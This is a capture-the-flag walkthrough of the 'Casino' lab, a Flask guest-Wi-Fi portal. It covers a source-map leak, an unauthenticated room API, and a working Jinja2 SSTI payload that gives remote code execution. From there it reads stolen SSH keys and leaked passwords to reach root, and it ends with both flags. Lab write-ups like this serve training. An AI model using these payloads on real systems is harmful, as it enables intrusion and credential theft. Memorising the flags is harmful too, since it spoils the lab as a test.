# Casino - Step-by-Step Guide

This is the teaching version of the Casino engagement. It walks through every
tool, command and decision in order so the chain can be reproduced on an
authorized instance of the lab.

- **Target:** `10.1.66.164`
- **Platform:** HackSmarter Labs - Casino (Medium), author Tyler Ramsbey
- **Scenario:** Wifi captive-portal assessment with only the portal IP provided
- **Attacker:** `10.200.146.160` (`tun0`)
- **Date:** 2026-12-19 UTC
- **Hostname observed on target:** `06649600ceb2` (container)
- **Author:** Sharat S Unnithan

> Only use these techniques against systems you own or have explicit written
> permission to test. This target is a disposable CTF lab.

---

## 0. Starting point

No credentials were supplied; only the IP of the guest Wifi captive portal:

```text
10.1.66.164
```

Confirm the VPN tunnel and create an evidence folder:

```bash
ip -brief addr
# tun0  UP  10.200.146.160/16

mkdir -p /home/shrdx/Documents/Casino/evidence
cd /home/shrdx/Documents/Casino
```

---

## 1. Reachability and full TCP scan

### Why

A full TCP scan finds every exposed service before choosing an attack path.
ICMP confirms the host is alive but never replaces the port scan.

### Commands

```bash
ping -c 2 -W 2 10.1.66.164
nmap -Pn -p- -T4 --open -oN evidence/ports.txt 10.1.66.164
```

### Result

```text
2 packets transmitted, 2 received, 0% packet loss, time 1002ms

Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
2222/tcp open  EtherNetIP-1
```

### Interpretation

- As with all `-p-` scans, the closed ports returned RST, so the open list is
  complete for TCP.
- The surface is small: SSH, HTTP and a second high SSH port.
- Port `2222` is labelled generically by nmap, but the version scan identifies
  SSH.

---

## 2. Service and version detection

### Command

```bash
nmap -Pn -sV -sC -p22,80,2222 -oN evidence/services.txt 10.1.66.164
```

### Key output

```text
22/tcp   open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux)
80/tcp   open  http  Werkzeug httpd 3.1.8 (Python 3.10.18)
2222/tcp open  ssh   OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
```

### What matters

- **Werkzeug/Flask on Python 3.10** means a Python web application. Keep SSTI
  and source-code disclosure in mind.
- HTTP `/` returns `302 FOUND` to `/login`.
- The two SSH daemons have different distro fingerprints. Port `2222`
  (Debian) later turned out to be the target container; port `22` is a
  different SSH service/namespace.

---

## 3. Explore the captive portal

### Fetch the login page

```bash
curl -s -D evidence/login_headers.txt -o evidence/login.html http://10.1.66.164/login
```

The page title is:

```text
Hack Smarter World - Guest WiFi & Portal
```

The login form posts two fields to `/login`:

- `room_number` (input `min=101 max=599`)
- `last_name`

No credentials were supplied for the lab, so the next step is to look for
information disclosure in the client-side assets and API.

---

## 4. JavaScript and source-map disclosure

### Inspect the page script reference

The login HTML contains a malformed but browser-parsed tag:

```html
<script> src="/static/js/app.min.js"></script>
```

### Fetch the minified JavaScript

```bash
curl -s http://10.1.66.164/static/js/app.min.js
```

```javascript
function initPortal(){console.log("Hack Smarter World WiFi Gateway Active");}
document.addEventListener("DOMContentLoaded",initPortal);
//# sourceMappingURL=app.min.js.map
```

The comment advertises a **source map**. Source maps are often deployed by
mistake alongside production JavaScript and can contain the original source
code in `sourcesContent`.

### Fetch the source map

```bash
curl -s -o evidence/app.min.js.map http://10.1.66.164/static/js/app.min.js.map
```

```json
{
  "sources": ["src/api/roomVerification.js"],
  "sourcesContent": [
    "// Front-Desk Kiosk API verification helper\nasync function checkRoomStatus(roomNum) {\n const res = await fetch('/api/v1/rooms/status?status=occupied');\n return await res.json();\n}\n"
  ]
}
```

The map exposes an internal API endpoint:

```text
GET /api/v1/rooms/status?status=occupied
```

---

## 5. IDOR: obtain valid guest credentials

### Why

The front-desk API was intended for kiosk use, but it was exposed without
authentication. Querying it returns every occupied room and its guest surname.

### Command

```bash
curl -s 'http://10.1.66.164/api/v1/rooms/status?status=occupied' \
  -o evidence/rooms_status.json
```

### Response excerpt

```json
{
  "filter": "occupied",
  "rooms": [
    {"guest_name": "Smith", "room_number": 105, "status": "occupied"},
    {"guest_name": "Johnson", "room_number": 107, "status": "occupied"},
    {"guest_name": "Williams", "room_number": 108, "status": "occupied"}
  ]
}
```

This is an **IDOR / missing authorization** issue: unauthenticated callers can
read room status and guest names. Any leaked pair is enough to authenticate to
the guest portal.

---

## 6. Log in as a guest

### Command

```bash
curl -i -c evidence/cookies.txt -X POST \
  -d 'room_number=105&last_name=Smith' \
  http://10.1.66.164/login
```

### Result

```text
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=...; HttpOnly; Path=/
```

Fetch the dashboard with the session cookie:

```bash
curl -s -b evidence/cookies.txt http://10.1.66.164/dashboard \
  -o evidence/dashboard.html
```

Relevant content:

```html
<h1 class="fw-bold display-6 mb-1">Welcome, James Smith!</h1>
...
Room 105 (Standard Guest)
```

We now have authenticated access to the guest dashboard.

---

## 7. SSTI on the profile page

### The input

The dashboard links to `/profile`. That page has a form with one interesting
field:

```html
<input type="text" ... id="display_name" name="display_name" value="James Smith">
```

On submit, the value is rendered back in:

```html
<h5>Welcome Back, <USER INPUT>!</h5>
```

Because the app is Flask/Jinja2, test for server-side template injection.

### Arithmetic probe

Submit:

```text
{{7*7}}
```

Result on `/profile`:

```text
Welcome Back, 49!
```

### Confirm Jinja2

Submit:

```text
{{7*'7'}}
```

Result:

```text
Welcome Back, 7777777!
```

Python's string multiplication is a strong Jinja2 confirmation. We have SSTI.

---

## 8. From SSTI to remote code execution

### Payload

Use the Flask `request` object to reach `os.popen` through the standard
builtins:

```jinja2
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

POST it to `/profile` as `display_name` and read the response:

```text
Welcome Back, uid=33(www-data) gid=33(www-data) groups=33(www-data)
06649600ceb2
www-data!
```

We have command execution as **www-data** in container `06649600ceb2`
(Debian GNU/Linux 11 / bullseye; host kernel 7.0.0-1010-aws x86_64).

For repeated commands, a small local Python helper can log in with the guest
session, POST the payload and parse the rendered alert. That helper is not
part of the repository.

---

## 9. User flag and credentials from george's home

### Local account discovery

```bash
grep -E 'sh$|/home' /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/bash
george:x:1000:1000::/home/george:/bin/bash
david:x:1001:1001::/home/david:/bin/bash
```

List home directories via the RCE helper:

```bash
ls -la /home/george /home/david
```

Both home directories are readable by www-data. `/home/george` contains
`user.txt`, `.bash_history` and `.ssh/`.

### User flag

```bash
cat /home/george/user.txt
```

```text
HSM{g30rg3_n33ds_b3tt3r_ssh_k3y_p3rms}
```

This is the **user flag**.

### .bash_history leak

```bash
cat /home/george/.bash_history
```

Relevant lines:

```text
ssh-keygen -t rsa -b 2048
cat .ssh/id_rsa.pub >> .ssh/authorized_keys
chmod 644 .ssh/id_rsa
...
su david
DavidPass2026!#
exit
...
mysql -u david -p'DavidPass2026!#' -h 127.0.0.1 resort_db
...
cat /var/log/provisioning.log
```

George's history leaks **david's password** (`DavidPass2026!#`) and hints that
`/var/log/provisioning.log` is worth reading.

### George's SSH key

`/home/george/.ssh/id_rsa` was readable and had been left mode `644`. It was
extracted through the SSTI command channel and stored **outside the public
repo** (private keys are blocked by GitHub push protection and should not be
published).

The key works on the container's SSH service on port `2222`:

```bash
ssh -i george_id_rsa -p 2222 george@10.1.66.164 'id; cat /home/george/user.txt'
```

```text
uid=1000(george) gid=1000(george) groups=1000(george)
HSM{g30rg3_n33ds_b3tt3r_ssh_k3y_p3rms}
```

The same key is rejected on port `22` (`Permission denied (publickey)`), which
is a different SSH service.

---

## 10. Pivot to david

David's password was reused for the system account. Switch from george:

```bash
ssh -tt -i george_id_rsa -p 2222 george@10.1.66.164 \
  "su - david -c 'id; ls -la /home/david'"
# Password: DavidPass2026!#
```

```text
uid=1001(david) gid=1001(david) groups=1001(david),4(adm)
```

David's key privilege is membership in the **adm** group, which can read
system logs.

---

## 11. Read protected logs as david

### The log file

```bash
ls -la /var/log/provisioning.log
```

```text
-rw-r----- 1 root adm 612 Dec 19 15:09 /var/log/provisioning.log
```

### Contents

```bash
cat /var/log/provisioning.log
```

```text
2026-08-01 03:14:02 [INFO] Starting automated cluster provisioning for Hack Smarter World host node...
2026-08-01 03:14:15 [INFO] Configuring network interfaces eth0 (VLAN 402)...
2026-08-01 03:14:22 [INFO] Initializing MariaDB production instance...
2026-08-01 03:14:28 [INFO] Seeding resort guest database tables...
2026-08-01 03:14:30 [SUCCESS] Applied security policy for root access.
2026-08-01 03:14:31 [DEBUG] Saved system root sync credential: R3s0rt_Sup3r_S3cr3t_R00t_2026!
2026-08-01 03:14:35 [INFO] Generating SSH host key certificates...
2026-08-01 03:14:45 [INFO] Deployment completed successfully.
```

Root credential leaked:

```text
R3s0rt_Sup3r_S3cr3t_R00t_2026!
```

---

## 12. Root and root flag

SSH as david or use the george -> david shell. `su` needs a TTY, so an
interactive shell (for example `ssh -tt` or Paramiko `invoke_shell`) is the
reliable way to feed the password.

```bash
su - root -c 'id; hostname; whoami; cat /root/root.txt; ls -la /root'
# Password: R3s0rt_Sup3r_S3cr3t_R00t_2026!
```

```text
uid=0(root) gid=0(root) groups=0(root)
06649600ceb2
root
HSM{r3s0rt_w1f1_c0mpete_syst3m_pwn3d!}
-rw------- 1 root root 39 Dec 19 15:09 root.txt
```

That is the **root flag**, verified live.

> Note: root SSH login with a password was refused on port 2222 even though
> the password was correct. `su - root` from david is the working path.

---

## 13. Cleanup

This engagement was read-only:

- No files, accounts, keys, services or configuration were modified on the
  target.
- No reverse shell or payload file was uploaded; command execution stayed in
  the existing web/RCE channel and SSH.
- The extracted private SSH key and unredacted loot are stored only outside
  the repo; the public evidence copy is redacted.

---

## 14. Command cheat sheet

| Purpose | Command |
| --- | --- |
| Full TCP scan | `nmap -Pn -p- -T4 --open -oN evidence/ports.txt 10.1.66.164` |
| Service scan | `nmap -Pn -sV -sC -p22,80,2222 -oN evidence/services.txt 10.1.66.164` |
| Fetch JS | `curl -s http://10.1.66.164/static/js/app.min.js` |
| Fetch source map | `curl -s http://10.1.66.164/static/js/app.min.js.map` |
| IDOR room list | `curl -s 'http://10.1.66.164/api/v1/rooms/status?status=occupied'` |
| Guest login | `curl -i -c cookies.txt -X POST -d 'room_number=105&last_name=Smith' http://10.1.66.164/login` |
| Dashboard | `curl -s -b cookies.txt http://10.1.66.164/dashboard` |
| SSTI probe | `display_name={{7*'7'}}` -> `7777777` |
| RCE payload | `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}` |
| Read user flag | `os.popen('cat /home/george/user.txt').read()` |
| SSH as george | `ssh -i george_id_rsa -p 2222 george@10.1.66.164` |
| Switch to david | `su - david` (password from `.bash_history`) |
| Read root creds | `cat /var/log/provisioning.log` |
| Become root | `su - root -c 'id; cat /root/root.txt'` |

---

## 15. Answers

| Question | Answer | Source |
| --- | --- | --- |
| What is the user flag? | `HSM{g30rg3_n33ds_b3tt3r_ssh_k3y_p3rms}` | `/home/george/user.txt` via SSTI RCE |
| What is the root flag? | `HSM{r3s0rt_w1f1_c0mpete_syst3m_pwn3d!}` | `/root/root.txt` as root via `su - root` |

Full plain-text notes: [`Casino_Walkthrough.txt`](Casino_Walkthrough.txt)  
Raw logs and outputs: [`evidence/`](evidence/)
